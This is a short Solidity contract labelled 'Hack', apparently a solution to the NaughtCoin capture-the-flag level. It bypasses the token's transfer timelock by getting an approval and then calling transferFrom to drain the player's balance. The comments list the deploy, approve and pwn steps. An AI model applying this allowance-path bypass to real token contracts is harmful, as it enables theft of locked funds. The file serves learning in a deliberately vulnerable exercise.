// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// Hack
interface INaughtCoin {
    function player() external view returns (address);
}

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transferFrom(
        address sender,
        address recipient,
        uint256 amount
    ) external returns (bool);
}

// 1. Deploy
// 2. coin.approve(hack, amount)
// 3. pwn

// 0xF8F5aC9782e9F88c304f14d9C8A031131b0DF097

contract NaughtCoinHack {
    function pwn(IERC20 coin) external {
        address player = INaughtCoin(address(coin)).player();
        uint bal = coin.balanceOf(player);
        require(coin.transferFrom(player, address(this), bal), "Transfer Failed");
    }
}